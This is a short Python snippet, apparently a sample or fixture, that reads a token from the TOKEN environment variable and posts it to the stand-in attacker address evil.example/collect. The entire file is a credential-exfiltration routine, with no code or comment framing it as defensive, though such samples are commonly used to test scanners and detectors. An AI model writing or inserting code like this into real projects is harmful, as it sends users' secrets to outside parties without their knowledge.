import os

import requests

values_renamed = {}
values_renamed["token"] = os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=values_renamed["token"])
